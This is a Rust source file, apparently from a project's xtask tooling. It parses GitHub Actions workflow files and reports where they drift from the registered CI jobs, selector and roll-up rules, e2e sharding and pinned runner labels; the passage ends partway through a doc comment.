//! Workflow ↔ `ci-job` drift check.
//!
//! Every job in the checked workflows must run its checks through exactly one
//! `cargo xtask ci-job <its name>` step, every registered entry point must have its job, and a
//! job the gate map selects must take its decision from the `changes` selector job, which asks
//! the map — otherwise the local run and the hosted run test different things and a local green
//! says nothing about CI. The `ci-result` roll-up needs every other job and fails on any failure,
//! so a skipped job never blocks a merge. A workflow holding a per-push job never runs on a push:
//! a merge into main runs only the cache warm (DL-676 item 7).
//! Setup — a step named as setup, or a repository-local composite action — must come before the
//! entry point, a local action must not call xtask itself, and each job's `runs-on` must match its
//! registered host, because that host decides which jobs act runs. No workflow, publishing ones
//! included, may run on a floating `-latest` label: that is a range, not a pin (DL-357).
//!
//! One kind of job cannot call its entry point: a job that judges a pull request must not run code
//! from it, and calling xtask means building the branch. Such a job is registered as an inline
//! script, and is held to the function its registration names instead.
//!
//! The workspace carries no YAML parser, so this is a strict line parser for the block-style
//! subset the workflows use. Anything it does not recognise is an error, never a guess.

use std::path::Path;

use anyhow::{Context, Result, bail};

use crate::action_pins;
use crate::ci_job::{
    self, Hosted, JOBS, ROLLUP_JOB, ROLLUP_RESULTS, ROLLUP_SCRIPT, SELECTOR_JOB, TEST_PACKAGES_ENV,
};
use crate::gate_map;

/// Step names a non-entry `run:` step may carry: runner setup, never a check.
const SETUP_PREFIXES: [&str; 3] = ["Install ", "Prepare ", "Free runner disk"];
/// Rustup components that are also registered tool names, so this rule can match one. The
/// toolchain action installs the minimal profile, so a job running one whose YAML never declares
/// it is red on the runner.
///
/// Its reach is exactly these two names, not every component: `llvm-tools-preview` is the one this
/// repo depends on and never declares, and cargo-llvm-cov adds it itself under `CI`. Widening the
/// rule to see it needs the registry to say which tools are components, not a longer list here.
const COMPONENTS: [&str; 2] = ["rustfmt", "clippy"];

#[derive(Clone, Debug, Default)]
pub struct Step {
    pub name: Option<String>,
    pub run: Option<String>,
    pub uses: Option<String>,
}

impl Step {
    /// A repository-local action (`uses: ./…`): setup by rule, its body checked by
    /// [`local_action_problems`].
    fn local_action(&self) -> Option<&str> {
        self.uses.as_deref().filter(|u| u.starts_with("./"))
    }
}

#[derive(Clone, Debug, Default)]
pub struct Job {
    pub id: String,
    pub runs_on: Option<String>,
    pub needs: Vec<String>,
    pub if_expr: Option<String>,
    pub body: String,
    pub steps: Vec<Step>,
    /// The job's `strategy:` block, when it has one.
    pub strategy: Option<Strategy>,
}

/// A job's `strategy:`: its own keys, and the keys directly under `matrix:` with their values as
/// written (a block value below a key reads as empty).
#[derive(Clone, Debug, Default)]
pub struct Strategy {
    pub keys: Vec<(String, String)>,
    pub matrix: Vec<(String, String)>,
    /// Every line under `matrix:` at any depth, comment removed, `include:` entries included:
    /// a `runs-on` built from a matrix key takes its values from these.
    pub matrix_lines: Vec<String>,
}

#[derive(Debug, Default)]
pub struct Workflow {
    pub on_block: Vec<String>,
    /// The `on:` block's lines with their indent, which [`events`] reads the triggers from.
    pub on_lines: Vec<(usize, String)>,
    /// What follows `on:` on its own line, comment removed: `push`, `[push, pull_request]` or a
    /// flow mapping. Empty for the block form.
    pub on_value: String,
    pub jobs: Vec<Job>,
}

/// `s` split at each top-level `sep`: one outside quotes and brackets. `None` when a bracket or
/// quote is left open, which no reader should guess past.
fn split_flow(s: &str, sep: char) -> Option<Vec<String>> {
    let mut out = Vec::new();
    let mut depth = 0usize;
    let mut quote: Option<char> = None;
    let mut cur = String::new();
    for c in s.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), _) => {}
            (None, '"' | '\'') => quote = Some(c),
            (None, '[' | '{') => depth += 1,
            (None, ']' | '}') => depth = depth.checked_sub(1)?,
            (None, c) if c == sep && depth == 0 => {
                out.push(std::mem::take(&mut cur));
                continue;
            }
            _ => {}
        }
        cur.push(c);
    }
    (quote.is_none() && depth == 0).then(|| {
        out.push(cur);
        out
    })
}

/// One event name, as a scalar or a mapping key: a plain word, quotes allowed.
fn event_name(raw: &str) -> Result<String> {
    let name = unquote(raw.trim());
    if name.is_empty() || !name.bytes().all(|b| b.is_ascii_lowercase() || b == b'_') {
        bail!("`{}` is not an event name", raw.trim());
    }
    Ok(name)
}

/// The key of one flow-mapping entry (`push: {…}`, `push:`, or a bare `push`).
fn flow_key(entry: &str) -> Result<String> {
    let e = entry.trim();
    match action_pins::mapping_colon(e) {
        Some(c) => event_name(&e[..c]),
        None => event_name(e),
    }
}

/// The events the workflow's `on:` names, in every form GitHub accepts: a scalar (`on: push`), a
/// flow sequence (`on: [push, pull_request]`), a flow mapping (`on: {push: {branches: [main]}}`),
/// a block sequence (`- push`) or a block mapping (`push:` with its filters below). Anything else
/// is an error, never an empty list: a trigger this cannot read is one no rule here checks.
pub fn events(wf: &Workflow) -> Result<Vec<String>> {
    let v = wf.on_value.trim();
    let block: Vec<&(usize, String)> = wf
        .on_lines
        .iter()
        .filter(|(_, t)| !t.is_empty() && !t.starts_with('#'))
        .collect();
    if !v.is_empty() {
        if !block.is_empty() {
            bail!("`on: {v}` has a block below it as well");
        }
        if let Some(inner) = v.strip_prefix('[') {
            let inner = inner
                .strip_suffix(']')
                .with_context(|| format!("`on: {v}` opens a sequence it never closes"))?;
            let items = split_flow(inner, ',')
                .with_context(|| format!("`on: {v}` has an unbalanced bracket or quote"))?;
            return items
                .iter()
                .filter(|i| !i.trim().is_empty())
                .map(|i| event_name(i))
                .collect();
        }
        if let Some(inner) = v.strip_prefix('{') {
            let inner = inner
                .strip_suffix('}')
                .with_context(|| format!("`on: {v}` opens a mapping it never closes"))?;
            let entries = split_flow(inner, ',')
                .with_context(|| format!("`on: {v}` has an unbalanced bracket or quote"))?;
            return entries
                .iter()
                .filter(|e| !e.trim().is_empty())
                .map(|e| flow_key(e))
                .collect();
        }
        return Ok(vec![event_name(v)?]);
    }
    let Some(ki) = block.first().map(|(i, _)| *i) else {
        bail!("`on:` names no trigger");
    };
    let mut out = Vec::new();
    for (indent, text) in block.into_iter().filter(|(i, _)| *i == ki) {
        let t = match action_pins::comment_at(text) {
            Some(c) => text[..c].trim_end(),
            None => text.as_str(),
        };
        if let Some(item) = t.strip_prefix("- ") {
            out.push(event_name(item)?);
        } else if t == "-" {
            bail!("line at indent {indent}: an empty sequence item under `on:`");
        } else {
            let c = action_pins::mapping_colon(t)
                .with_context(|| format!("`{t}` under `on:` is neither `- event` nor `event:`"))?;
            out.push(event_name(&t[..c])?);
        }
    }
    Ok(out)
}

struct Line<'a> {
    no: usize,
    indent: usize,
    text: &'a str,
}

impl Line<'_> {
    fn significant(&self) -> bool {
        !self.text.is_empty() && !self.text.starts_with('#')
    }
}

fn lines(src: &str) -> Result<Vec<Line<'_>>> {
    src.lines()
        .enumerate()
        .map(|(i, raw)| {
            let body = raw.trim_start_matches(' ');
            if body.starts_with('\t') {
                bail!("line {}: tab indentation", i + 1);
            }
            Ok(Line {
                no: i + 1,
                indent: raw.len() - body.len(),
                text: body.trim_end(),
            })
        })
        .collect()
}

fn split_key(text: &str) -> Option<(&str, &str)> {
    if let Some(k) = text.strip_suffix(':') {
        return Some((k, ""));
    }
    let (k, v) = text.split_once(": ")?;
    Some((k, v.trim()))
}

fn unquote(v: &str) -> String {
    for q in ['"', '\''] {
        if v.len() >= 2 && v.starts_with(q) && v.ends_with(q) {
            return v[1..v.len() - 1].to_owned();
        }
    }
    v.to_owned()
}

/// The lines after `lines[start]` indented deeper than `indent`, up to the next significant
/// line that is not.
fn block<'a, 'b>(ls: &'b [Line<'a>], start: usize, indent: usize) -> &'b [Line<'a>] {
    let end = ls[start + 1..]
        .iter()
        .position(|l| l.significant() && l.indent <= indent)
        .map_or(ls.len(), |p| start + 1 + p);
    &ls[start + 1..end]
}

/// The top-level keys this parser reads a block from. Each must be spelled exactly bare: any other
/// spelling is refused, never read as absent — a `jobs` block read as absent is a workflow with
/// zero jobs, and zero jobs owe no entry point.
const READ_KEYS: [&str; 2] = ["on", "jobs"];

/// A top-level line's key and its value, trailing comment removed. The key is kept as written.
fn top_key(l: &Line<'_>) -> Result<(String, String)> {
    let t = match action_pins::comment_at(l.text) {
        Some(i) => l.text[..i].trim_end(),
        None => l.text,
    };
    let Some(c) = action_pins::mapping_colon(t) else {
        bail!(
            "line {}: `{}` is not a `key:` line this parser can read",
            l.no,
            l.text
        );
    };
    let (key, value) = (&t[..c], t[c + 1..].trim());
    let bare = unquote(key.trim());
    if let Some(want) = READ_KEYS.iter().find(|k| k.eq_ignore_ascii_case(&bare)) {
        let exact = key == *want && (*want != "jobs" || value.is_empty());
        if !exact {
            bail!(
                "line {}: `{}` may be the `{want}` key, but not in the one spelling this parser \
                 reads; write it as `{want}:`{}",
                l.no,
                l.text,
                if *want == "jobs" {
                    " with the jobs on the lines below"
                } else {
                    ""
                }
            );
        }
    }
    Ok((key.to_owned(), value.to_owned()))
}

pub fn parse(src: &str) -> Result<Workflow> {
    if let Some((no, why)) = action_pins::yaml_refusals(src).into_iter().next() {
        bail!("line {no}: {why}");
    }
    let ls = lines(src)?;
    let mut wf = Workflow::default();
    let mut seen = std::collections::BTreeSet::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() {
            i += 1;
            continue;
        }
        if l.indent != 0 {
            bail!("line {}: unexpected indentation at top level", l.no);
        }
        let (key, value) = top_key(l)?;
        if !seen.insert(unquote(key.trim())) {
            bail!(
                "line {}: top-level key `{key}` appears twice; which one GitHub reads is not \
                 this parser's to guess",
                l.no
            );
        }
        let body = block(&ls, i, 0);
        match key.as_str() {
            "on" => {
                wf.on_block = body.iter().map(|b| b.text.to_owned()).collect();
                wf.on_lines = body.iter().map(|b| (b.indent, b.text.to_owned())).collect();
                wf.on_value = value;
            }
            "jobs" => wf.jobs = parse_jobs(body)?,
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(wf)
}

fn parse_jobs(ls: &[Line<'_>]) -> Result<Vec<Job>> {
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        return Ok(Vec::new());
    };
    let ji = first.indent;
    let mut jobs = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() {
            i += 1;
            continue;
        }
        let Some((id, "")) = split_key(l.text).filter(|_| l.indent == ji) else {
            bail!("line {}: expected a job id at indent {ji}", l.no);
        };
        let body = block(ls, i, ji);
        jobs.push(parse_job(id, body)?);
        i += 1 + body.len();
    }
    Ok(jobs)
}

fn parse_job(id: &str, ls: &[Line<'_>]) -> Result<Job> {
    let mut job = Job {
        id: id.to_owned(),
        body: ls.iter().map(|l| l.text).collect::<Vec<_>>().join("\n"),
        ..Job::default()
    };
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        bail!("job {id} is empty");
    };
    let ki = first.indent;
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let (key, value) =
            split_key(l.text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        match key {
            "needs" if value.is_empty() => {
                for item in body.iter().filter(|b| b.significant()) {
                    let v = item
                        .text
                        .strip_prefix("- ")
                        .with_context(|| format!("line {}: expected `- job`", item.no))?;
                    job.needs.push(unquote(v));
                }
            }
            "needs" => {
                let v = value.trim_start_matches('[').trim_end_matches(']');
                job.needs = v
                    .split(',')
                    .map(|s| unquote(s.trim()))
                    .filter(|s| !s.is_empty())
                    .collect();
            }
            "if" => job.if_expr = Some(unquote(value)),
            "runs-on" => job.runs_on = Some(unquote(value)),
            "steps" => job.steps = parse_steps(body)?,
            "strategy" => job.strategy = Some(parse_strategy(body)?),
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(job)
}

/// The `key: value` lines of `ls` at its first significant indent, each with its block below.
fn mapping<'b, 'a>(ls: &'b [Line<'a>]) -> Result<Vec<(String, String, &'b [Line<'a>])>> {
    let Some(ki) = ls.iter().find(|l| l.significant()).map(|l| l.indent) else {
        return Ok(Vec::new());
    };
    let mut out = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let text = match action_pins::comment_at(l.text) {
            Some(c) => l.text[..c].trim_end(),
            None => l.text,
        };
        let (key, value) =
            split_key(text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        out.push((key.to_owned(), value.to_owned(), body));
        i += 1 + body.len();
    }
    Ok(out)
}

fn parse_strategy(ls: &[Line<'_>]) -> Result<Strategy> {
    let mut s = Strategy::default();
    for (key, value, body) in mapping(ls)? {
        if key == "matrix" {
            s.matrix = mapping(body)?.into_iter().map(|(k, v, _)| (k, v)).collect();
            s.matrix_lines = body
                .iter()
                .filter(|l| l.significant())
                .map(|l| match action_pins::comment_at(l.text) {
                    Some(c) => l.text[..c].trim_end().to_owned(),
                    None => l.text.to_owned(),
                })
                .collect();
        }
        s.keys.push((key, value));
    }
    Ok(s)
}

fn parse_steps(ls: &[Line<'_>]) -> Result<Vec<Step>> {
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        return Ok(Vec::new());
    };
    let si = first.indent;
    let ki = si + 2;
    let mut steps: Vec<Step> = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let text = if l.indent == si {
            let rest = l
                .text
                .strip_prefix("- ")
                .with_context(|| format!("line {}: expected a `- ` step item", l.no))?;
            steps.push(Step::default());
            rest
        } else if l.indent == ki {
            l.text
        } else {
            bail!("line {}: unexpected indentation inside steps", l.no);
        };
        let step = steps
            .last_mut()
            .with_context(|| format!("line {}: key before any step item", l.no))?;
        let (key, value) =
            split_key(text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        match key {
            "name" => step.name = Some(unquote(value)),
            "run" if value.starts_with('|') || value.starts_with('>') => {
                let indent = body
                    .iter()
                    .find(|b| b.significant())
                    .map_or(0, |b| b.indent);
                // A comment at or above the key's indent belongs to the next step, not the script.
                let text: Vec<String> = body
                    .iter()
                    .filter(|b| !(b.text.starts_with('#') && b.indent <= ki))
                    .map(|b| {
                        if b.text.is_empty() {
                            String::new()
                        } else {
                            format!("{}{}", " ".repeat(b.indent.saturating_sub(indent)), b.text)
                        }
                    })
                    .collect();
                step.run = Some(text.join("\n").trim().to_owned());
            }
            "run" => step.run = Some(unquote(value)),
            "uses" => step.uses = Some(unquote(value)),
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(steps)
}

/// The exact `if:` a path-filtered job carries. `!cancelled()` keeps it alive when the selector
/// fails, and `!= 'false'` makes a missing output run the job rather than skip it: a skipped job
/// reports success to a required check, so the fail-safe direction is to run.
pub fn filtered_if(key: &str) -> String {
    format!("${{{{ !cancelled() && needs.{SELECTOR_JOB}.outputs.{key} != 'false' }}}}")
}

fn selector_output(key: &str) -> String {
    format!("{key}: ${{{{ steps.select.outputs.{key} }}}}")
}

/// The selector output naming the hosted test job's packages, and the env line its entry step
/// reads it through.
const TEST_PACKAGES_OUTPUT: &str = "test_packages";

fn test_packages_env() -> String {
    format!("{TEST_PACKAGES_ENV}: ${{{{ needs.{SELECTOR_JOB}.outputs.{TEST_PACKAGES_OUTPUT} }}}}")
}

/// The env line each e2e shard's entry step reads its `<index>/<total>` through.
fn e2e_shard_env() -> String {
    format!(
        "{}: ${{{{ matrix.shard }}}}/{}",
        ci_job::E2E_SHARD_ENV,
        ci_job::E2E_SHARDS
    )
}

/// Problems with the hosted e2e job's sharding. Its matrix is one key, `shard`, listing exactly
/// `1..=E2E_SHARDS`: a shard missing from the list is a part of the matrix no runner runs, and an
/// extra key, `include` or `exclude` reshapes the shards out of this rule's sight. The total each
/// shard is handed is the same number, or some tests run twice and others never. `fail-fast` is
/// off so one red shard cannot cancel the others' verdicts, and the name carries the total so a
/// stale one is visible. The roll-up needing `e2e` covers every shard: a matrix job's result is
/// all of its shards'.
fn e2e_shard_problems(file: &str, job: &Job) -> Vec<String> {
    let n = ci_job::E2E_SHARDS;
    let mut out = Vec::new();
    let mut say = |what: String| {
        out.push(format!(
            "{file}: job `{}` {what} (E2E_SHARDS = {n} in xtask/src/ci_job.rs)",
            job.id
        ))
    };
    let list: Vec<String> = (1..=n).map(|i| i.to_string()).collect();
    let want_matrix = vec![("shard".to_owned(), format!("[{}]", list.join(", ")))];
    match &job.strategy {
        None => say("must shard by a `strategy:` matrix".to_owned()),
        Some(s) => {
            if s.matrix != want_matrix {
                say(format!(
                    "must carry exactly `matrix: {{ shard: {} }}`, found {:?}",
                    want_matrix[0].1, s.matrix
                ));
            }
            let fail_fast = s.keys.iter().find(|(k, _)| k == "fail-fast");
            if fail_fast.map(|(_, v)| v.as_str()) != Some("false") {
                say("must set `fail-fast: false`, so one red shard never cancels the rest".into());
            }
            let other: Vec<&str> = s
                .keys
                .iter()
                .map(|(k, _)| k.as_str())
                .filter(|k| !["fail-fast", "matrix"].contains(k))
                .collect();
            if !other.is_empty() {
                say(format!("must not set {other:?} in its strategy"));
            }
        }
    }
    let env = e2e_shard_env();
    let env_lines: Vec<&str> = job
        .body
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with(&format!("{}:", ci_job::E2E_SHARD_ENV)))
        .collect();
    if env_lines != [env.as_str()] {
        say(format!(
            "must pass `{env}` to its entry point once, found {env_lines:?}"
        ));
    }
    let name = format!("name: e2e (Playwright · shard ${{{{ matrix.shard }}}}/{n})");
    if !job.body.lines().any(|l| l.trim() == name) {
        say(format!("must be named `{name}`"));
    }
    out
}

/// The exact `if:` the roll-up carries: it runs whatever its needs ended as.
pub const ROLLUP_IF: &str = "${{ always() }}";

/// Problems with the roll-up job: it needs every other job, runs always, takes no action, and
/// runs only [`ROLLUP_SCRIPT`] over [`ROLLUP_RESULTS`].
fn rollup_problems(file: &str, wf: &Workflow, job: &Job) -> Vec<String> {
    let mut out = Vec::new();
    for other in wf.jobs.iter().filter(|j| j.id != job.id) {
        if !job.needs.contains(&other.id) {
            out.push(format!(
                "{file}: `{ROLLUP_JOB}` must `needs: {}`, or that job's failure never blocks a \
                 merge",
                other.id
            ));
        }
    }
    if job.if_expr.as_deref() != Some(ROLLUP_IF) {
        out.push(format!(
            "{file}: `{ROLLUP_JOB}` must carry `if: {ROLLUP_IF}`, found {:?}",
            job.if_expr
        ));
    }
    if job.steps.iter().any(|s| s.uses.is_some()) {
        out.push(format!("{file}: `{ROLLUP_JOB}` takes no action"));
    }
    let scripts: Vec<&str> = job.steps.iter().filter_map(|s| s.run.as_deref()).collect();
    if scripts != [ROLLUP_SCRIPT] {
        out.push(format!(
            "{file}: `{ROLLUP_JOB}` must run exactly the roll-up script in xtask/src/ci_job.rs, \
             found {scripts:?}"
        ));
    }
    if !job.body.lines().any(|l| l.trim() == ROLLUP_RESULTS) {
        out.push(format!(
            "{file}: `{ROLLUP_JOB}` must set `{ROLLUP_RESULTS}`"
        ));
    }
    out.extend(
        (!job
            .runs_on
            .as_deref()
            .is_some_and(|r| r.starts_with("ubuntu-")))
        .then(|| {
            format!(
                "{file}: `{ROLLUP_JOB}` must run on `ubuntu-*`, found {:?}",
                job.runs_on
            )
        }),
    );
    out
}

/// Problems with `wf` (the text of workflow file `file`) against the registered jobs.
pub fn problems(file: &str, wf: &Workflow) -> Vec<String> {
    let mut out = Vec::new();
    for line in &wf.on_block {
        let t = line.trim_start_matches("- ");
        if t.starts_with("paths:") || t.starts_with("paths-ignore:") {
            out.push(format!(
                "{file}: workflow-level `{t}` filters CI in a way the gate map cannot see; \
                 the one change map is xtask/src/gate_map.rs"
            ));
        }
    }
    for key in ["paths:", "paths-ignore:"] {
        if wf.on_value.contains(key) {
            out.push(format!(
                "{file}: workflow-level `{key}` filters CI in a way the gate map cannot see; the \
                 one change map is xtask/src/gate_map.rs"
            ));
        }
    }
    let holds_per_push = JOBS.iter().any(|j| j.workflow == file && j.per_push);
    match events(wf) {
        _ if !holds_per_push => {}
        Ok(ev) if ev.iter().any(|e| e == "push") => out.push(format!(
            "{file}: it runs on `push`, so a merge into main re-runs its checks; a merge runs \
             only the cache warm (DL-676 item 7)"
        )),
        Ok(_) => {}
        Err(e) => out.push(format!(
            "{file}: its `on:` triggers cannot be read, so whether a merge re-runs its checks is \
             unknown: {e:#}"
        )),
    }
    let mapped = gate_map::mapped_jobs();
    let filtered: Vec<_> = JOBS
        .iter()
        .filter(|j| j.workflow == file && mapped.contains(&j.name))
        .collect();

    for job in &wf.jobs {
        if job.id == ROLLUP_JOB {
            out.extend(rollup_problems(file, wf, job));
            continue;
        }
        if let Some(Hosted::InlineScript(script_problems)) = ci_job::job(&job.id)
            .filter(|j| j.workflow == file)
            .map(|j| j.hosted)
        {
            out.extend(inline_script_problems(file, job, script_problems));
            out.extend(host_problem(file, job));
            continue;
        }
        let run_steps: Vec<&Step> = job.steps.iter().filter(|s| s.run.is_some()).collect();
        let entry = if job.id == SELECTOR_JOB {
            "cargo xtask gate-plan --github-output ".to_owned()
        } else if ci_job::job(&job.id).is_some_and(|j| j.workflow == file) {
            format!("cargo xtask ci-job {}", job.id)
        } else {
            out.push(format!(
                "{file}: job `{}` has no `cargo xtask ci-job` entry point",
                job.id
            ));
            continue;
        };
        let is_entry = |s: &Step| {
            let run = s.run.as_deref().unwrap_or("");
            if job.id == SELECTOR_JOB {
                run.starts_with(&entry)
            } else {
                run == entry
            }
        };
        let entries = run_steps.iter().filter(|s| is_entry(s)).count();
        if entries != 1 {
            out.push(format!(
                "{file}: job `{}` must run `{}` in exactly one step, found {entries}",
                job.id,
                entry.trim_end()
            ));
        }
        for s in run_steps.iter().filter(|s| !is_entry(s)) {
            let name = s.name.as_deref().unwrap_or("<unnamed>");
            let run = s.run.as_deref().unwrap_or("");
            if !SETUP_PREFIXES.iter().any(|p| name.starts_with(p)) || run.contains("xtask") {
                out.push(format!(
                    "{file}: job `{}` step `{name}` runs `{}` outside its entry point; \
                     checks belong in `cargo xtask ci-job {}`, and a setup step's name starts \
                     with one of {SETUP_PREFIXES:?}",
                    job.id,
                    run.lines().next().unwrap_or(""),
                    job.id
                ));
            }
        }
        // Setup after the entry point would run after the checks it exists to serve: a language
        // server installed after `ci-job test` is one the tests never had.
        if let Some(at) = job.steps.iter().position(is_entry) {
            for s in &job.steps[at + 1..] {
                let setup = s.local_action().or_else(|| {
                    s.run
                        .as_ref()
                        .and(s.name.as_deref())
                        .filter(|n| SETUP_PREFIXES.iter().any(|p| n.starts_with(p)))
                });
                if let Some(what) = setup {
                    out.push(format!(
                        "{file}: job `{}` runs setup `{what}` after its entry point; setup \
                         belongs before `{}`",
                        job.id,
                        entry.trim_end()
                    ));
                }
            }
        }
        if let Some(j) = ci_job::job(&job.id).filter(|j| j.workflow == file) {
            for c in COMPONENTS.iter().filter(|c| {
                j.tools.iter().any(|t| t.what == **c)
                    && !job
                        .body
                        .lines()
                        .any(|l| l.starts_with("components:") && l.contains(*c))
            }) {
                out.push(format!(
                    "{file}: job `{}` runs `{c}`, which the minimal toolchain profile omits; \
                     its `Install Rust toolchain` step must declare `components: …{c}…`",
                    job.id
                ));
            }
        }
        out.extend(host_problem(file, job));
        if job.id == ci_job::E2E && ci_job::job(ci_job::E2E).is_some_and(|j| j.workflow == file) {
            out.extend(e2e_shard_problems(file, job));
        }
        let refs_selector = job
            .if_expr
            .as_deref()
            .is_some_and(|e| e.contains(&format!("needs.{SELECTOR_JOB}")));
        match filtered.iter().find(|j| j.name == job.id) {
            Some(j) => {
                let want = filtered_if(&j.output_key());
                if !job.needs.iter().any(|n| n == SELECTOR_JOB) {
                    out.push(format!(
                        "{file}: path-filtered job `{}` must `needs: {SELECTOR_JOB}`",
                        job.id
                    ));
                }
                if job.if_expr.as_deref() != Some(want.as_str()) {
                    out.push(format!(
                        "{file}: path-filtered job `{}` must carry `if: {want}`, found {:?}",
                        job.id, job.if_expr
                    ));
                }
                // The selection narrows the test job only through its entry step's env.
                if j.name == "test" && !job.body.lines().any(|l| l.trim() == test_packages_env()) {
                    out.push(format!(
                        "{file}: job `test` must pass `{}` to its entry point",
                        test_packages_env()
                    ));
                }
            }
            None if refs_selector => out.push(format!(
                "{file}: job `{}` is filtered in the workflow but not in xtask/src/gate_map.rs",
                job.id
            )),
            None => {}
        }
    }
    // A job the map selects by path (`gate_map::PATH_JOBS`) is itself the required check: a
    // skipped one reports success, and its `if:` runs it when the selector fails. The tier jobs
    // are rolled into one check instead, so the ruleset names one check, not one per job.
    let by_tier = filtered
        .iter()
        .any(|j| gate_map::HOSTED.iter().any(|(name, _)| *name == j.name));
    if by_tier && !wf.jobs.iter().any(|j| j.id == ROLLUP_JOB) {
        out.push(format!(
            "{file}: jobs the map may skip need the `{ROLLUP_JOB}` roll-up, the one required \
             check a skipped job cannot block"
        ));
    }

    for j in JOBS.iter().filter(|j| j.workflow == file) {
        if !wf.jobs.iter().any(|w| w.id == j.name) {
            out.push(format!(
                "{file}: entry point `ci-job {}` has no workflow job",
                j.name
            ));
        }
    }
    if !filtered.is_empty() {
        match wf.jobs.iter().find(|w| w.id == SELECTOR_JOB) {
            None => out.push(format!(
                "{file}: path-filtered jobs exist but the `{SELECTOR_JOB}` selector job does not"
            )),
            Some(sel) => {
                let keys = filtered.iter().map(|j| j.output_key()).chain(
                    filtered
                        .iter()
                        .any(|j| j.name == "test")
                        .then(|| TEST_PACKAGES_OUTPUT.to_owned()),
                );
                for key in keys {
                    let want = selector_output(&key);
                    if !sel.body.lines().any(|l| l.trim() == want) {
                        out.push(format!(
                            "{file}: `{SELECTOR_JOB}` must declare the output `{want}`"
                        ));
                    }
                }
            }
        }
    }
    out
}

/// A registered job whose `runs-on` is not its registered host.
fn host_problem(file: &str, job: &Job) -> Option<String> {
    let j = ci_job::job(&job.id).filter(|j| j.workflow == file)?;
    let want = match j.host {
        ci_job::Host::MacOs => "macos-",
        ci_job::Host::Any => "ubuntu-",
    };
    (!job.runs_on.as_deref().is_some_and(|r| r.starts_with(want))).then(|| {
        format!(
            "{file}: job `{}` must run on `{want}*` (its registered host, which decides \
             whether act runs it), found {:?}",
            job.id, job.runs_on
        )
    })
}

/// The suffix of a runner label GitHub moves to a new image on its own date. Such a label is a
/// range, not a pin (DL-357): the image a job runs on would change with nobody deciding it.
const FLOATING_LABEL: &str = "-latest";

/// One label as written: trailing comment removed, quotes gone.
fn label(raw: &str) -> String {
    let t = match action_pins::comment_at(raw) {
        Some(c) => raw[..c].trim(),
        None => raw.trim(),
    };
    unquote(t)
}

/// The labels `job` may run on, or why they cannot be read. A `runs-on` built from a matrix key
/// (`${{ matrix.os }}`) yields every value that key takes in the job's matrix, `include:` entries
/// included; any other expression is unreadable, never assumed exact.
fn runner_labels(job: &Job) -> std::result::Result<Vec<String>, String> {
    let Some(raw) = job.runs_on.as_deref() else {
        return Ok(Vec::new());
    };
    let v = label(raw);
    let list = |inner: &str| -> std::result::Result<Vec<String>, String> {
        split_flow(inner, ',')
            .map(|items| {
                items
                    .iter()
                    .map(|i| label(i))
                    .filter(|i| !i.is_empty())
                    .collect()
            })
            .ok_or_else(|| format!("has an unbalanced `runs-on: {v}`"))
    };
    if v.is_empty() {
        return Err("has a block `runs-on:` this check cannot read; write the label inline".into());
    }
    if let Some(inner) = v.strip_prefix('[').and_then(|r| r.strip_suffix(']')) {
        return list(inner);
    }
    if !v.contains("${{") {
        return Ok(vec![v]);
    }
    let key = v
        .strip_prefix("${{")
        .and_then(|r| r.strip_suffix("}}"))
        .and_then(|e| e.trim().strip_prefix("matrix."))
        .filter(|k| !k.is_empty() && k.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_'))
        .ok_or_else(|| {
            format!(
                "builds `runs-on: {v}` from an expression this check cannot resolve; name the \
                 label, or `${{{{ matrix.<key> }}}}`"
            )
        })?;
    let mut out = Vec::new();
    for line in job.strategy.iter().flat_map(|s| &s.matrix_lines) {
        let t = line.strip_prefix("- ").unwrap_or(line);
        let Some(c) = action_pins::mapping_colon(t) else {
            continue;
        };
        if unquote(t[..c].trim()) != key {
            continue;
        }
        let value = label(&t[c + 1..]);
        match value.strip_prefix('[').and_then(|r| r.strip_suffix(']')) {
            Some(inner) => out.extend(list(inner)?),
            None if value.is_empty() => {
                return Err(format!(
                    "builds `runs-on` from matrix key `{key}`, whose block value this check \
                     cannot read"
                ));
            }
            None => out.push(value),
        }
    }
    if out.is_empty() {
        return Err(format!(
            "builds `runs-on: {v}` from matrix key `{key}`, which its matrix never sets"
        ));
    }
    Ok(out)
}

/// Problems with the runner labels in `wf`: none may float, and, in a workflow act reads, a
/// Linux job runs on the one label act maps ([`crate::act::UBUNTU_LABEL`]).
pub fn runner_label_problems(file: &str, wf: &Workflow, act_reads: bool) -> Vec<String> {
    let mut out = Vec::new();
    for job in &wf.jobs {
        let labels = match runner_labels(job) {
            Ok(l) => l,
            Err(why) => {
                out.push(format!("{file}: job `{}` {why}", job.id));
                continue;
            }
        };
        for l in labels {
            if l.to_ascii_lowercase().ends_with(FLOATING_LABEL) {
                out.push(format!(
                    "{file}: job `{}` runs on `{l}`, a floating label GitHub moves to a new image \
                     on its own date; name the exact image it means today (DL-357)",
                    job.id
                ));
            } else if act_reads && l.starts_with("ubuntu-") && l != crate::act::UBUNTU_LABEL {
                out.push(format!(
                    "{file}: job `{}` runs on `{l}`, but act maps only `{}` (`-P` in \
                     xtask/src/act.rs); locally it would run on an image nobody chose, or not at \
                     all",
                    job.id,
                    crate::act::UBUNTU_LABEL
                ));
            }
        }
    }
    out
}

/// Problems with a job registered as [`Hosted::InlineScript`]: it is one `run:` script, it takes
/// no action, and the script passes the rule its entry point registered.
///
/// No action at all, not "no checkout": the job judges a pull request without running anything
/// from it, and any action is code this file does not hold to the rule.
